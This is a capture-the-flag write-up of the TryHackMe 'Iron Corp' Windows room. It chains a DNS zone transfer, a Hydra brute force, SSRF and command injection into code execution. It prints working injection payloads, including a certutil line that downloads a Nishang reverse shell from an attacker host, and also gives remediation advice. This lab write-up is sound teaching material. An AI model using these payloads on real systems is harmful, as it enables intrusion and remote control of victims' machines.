# TryHackMe — Iron Corp

**Platform:** TryHackMe
**Difficulty:** Hard
**OS:** Windows
**Domain:** `ironcorp.me`
**Skills:** DNS zone transfer, HTTP Basic Auth brute-forcing, Server-Side Request Forgery (SSRF), SSRF-chained OS command injection, double URL encoding, reverse shell staging (Nishang)

> This writeup redacts credentials, keeping the method visible without handing over the room's answers (both flags have been omitted rather than shown, in line with good writeup etiquette).

## Summary

Iron Corp is a hard-rated Windows room demonstrating how a DNS misconfiguration can unravel an entire network's internal structure. An unrestricted DNS zone transfer leaks two internal-only subdomains, one of which hosts an admin panel vulnerable to credential brute-forcing. Inside that panel, a search feature turns out to be vulnerable to SSRF — and critically, SSRF here isn't just a read primitive: the internal service it reaches is itself vulnerable to OS command injection, turning blind SSRF into full remote code execution through a single chained request.

## Enumeration

### Nmap

The scan revealed DNS (53), RPC/SMB (135, etc.), RDP (3389), and two HTTP services on non-standard ports — **8080** and **11025**. The default virtual host on both simply displayed a static "Coming Soon" page.

### DNS Zone Transfer

Given the exposed DNS service and a known domain name, an unauthenticated zone transfer was attempted directly against the target:

```bash
dig @10.10.224.102 ironcorp.me axfr
```

This succeeded — a properly configured DNS server should **never** allow zone transfers to arbitrary, unauthenticated clients — and leaked the domain's full internal zone data, including two previously-unknown subdomains:

```
admin.ironcorp.me
internal.ironcorp.me
```

Both were added to `/etc/hosts`.

### Subdomain Reconnaissance

- `internal.ironcorp.me:11025` returned a `403 Forbidden` — access appeared to be restricted to requests originating from the server itself (an IP-based or loopback-based restriction).
- `admin.ironcorp.me:11025` presented an HTTP Basic Authentication login prompt.

## Initial Access

### Brute-Forcing the Admin Panel

Guessing the username as `admin`, the login was brute-forced with Hydra against a common password list:

```bash
hydra -l admin -P /opt/SecLists/Passwords/richelieu-french-top5000.txt -s 11025 admin.ironcorp.me http-get
```

This recovered valid credentials:

```
admin : [REDACTED]
```

Logging in presented a simple **search** feature.

### Discovering SSRF

Suspecting the search feature made a server-side request based on user input, it was tested by pointing it at a locally-hosted test file (served via a local Python web server) and observing whether the server fetched and displayed its contents:

```bash
python3 -m http.server 80
```

The search page successfully retrieved and printed the file's contents — confirming a **non-blind SSRF**: the application makes an outbound request to an attacker-supplied URL and reflects the response directly back, rather than only revealing success/failure indirectly.

### Reaching the Internal Service

Since the vulnerable application runs server-side (and was therefore able to satisfy `internal.ironcorp.me`'s loopback/server-origin restriction on its own), the SSRF primitive was used to reach the previously forbidden `internal.ironcorp.me:11025` by routing the request through the admin panel itself:

```
http://admin.ironcorp.me:11025/?r=http://internal.ironcorp.me:11025/name.php?name=
```

This returned a response from the internal application, including a username, **`Equinox`** — strongly suggesting the `name` parameter reflects or otherwise processes its input in some meaningful way.

### Command Injection via the SSRF Chain

Testing whether the internal `name.php` endpoint's `name` parameter was itself vulnerable to **OS command injection** (using a pipe `|` to chain a second command after a seed value), relayed through the SSRF:

```
http://admin.ironcorp.me:11025/?r=http://internal.ironcorp.me:11025/name.php?name=Equinox|whoami
```

The response included the output of `whoami` — confirming full, unauthenticated (from the external attacker's perspective) remote code execution on the internal service, reachable only via the SSRF chain.

## Exploitation — Shell Delivery

A PowerShell reverse shell (from the **Nishang** toolkit) was staged on a local Python web server, and the injection was used to make the target fetch it with `certutil` (a built-in Windows LOLBin commonly abused for downloading files):

```
http://internal.ironcorp.me:11025/name.php?name=Equinox|Certutil+-urlcache+-f+http://<attacker-ip>:1234/nish.ps1+nish.ps1
```

Since the request needed to pass through the SSRF relay (itself a URL parameter) *and* then be interpreted correctly by the internal command shell, the payload required careful handling — Burp Suite was used to intercept and adjust encoding, applying **double URL encoding** where needed so special characters survived both layers of parsing intact.

With the script staged on disk, it was executed, with a `netcat` listener running on the attacker machine to catch the callback:

```
http://internal.ironcorp.me:11025/name.php?name=Equinox|powershell.exe+.\nish.ps1
```

This returned a fully interactive PowerShell reverse shell. The user flag was retrieved from the resulting session.

## Privilege Escalation / Final Flag

Attempting to browse a `superadmin` directory directly was denied due to insufficient permissions. Rather than pursuing a full privilege escalation chain, the room's final flag file was readable directly from the current context without needing elevated access, and was retrieved to complete the room.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Unrestricted DNS zone transfer | The authoritative DNS server allowed AXFR requests from any client | Restrict zone transfers to explicitly authorized secondary DNS servers only; this is one of the most basic and consequential DNS misconfigurations to check for |
| Weak admin credentials | A guessable username (`admin`) paired with a weak, wordlist-crackable password | Enforce strong, unique credentials and account lockout/rate limiting on authentication endpoints |
| SSRF in the admin search feature | User-controllable input was used directly to construct a server-side outbound HTTP request, with no URL/host validation | Validate and restrict outbound requests to an explicit allow-list; block requests to internal/private address ranges and unexpected hosts |
| "Internal-only" access control bypassed by SSRF | The internal service trusted requests based solely on their originating IP/network position, assuming only the legitimate server would ever make such requests | Never treat network position alone as an authentication/authorization boundary; internal services should still authenticate and validate requests even when "only" reachable from trusted hosts, since SSRF routinely defeats this assumption |
| OS command injection on the internal service | User input was passed unsanitized into a shell command | Never construct shell commands from user input; use parameterized APIs/functions instead, and apply strict input validation as defense in depth |

## Tools Used

- `nmap` — port/service scanning
- `dig` — DNS zone transfer enumeration
- Hydra — HTTP Basic Auth brute-forcing
- Python's built-in HTTP server — SSRF confirmation and payload staging
- Burp Suite — request interception and double URL-encoding of the injection payload
- Nishang (PowerShell reverse shell) — shell delivery
- `certutil` (LOLBin) — in-target payload download
- `netcat` — reverse shell listener
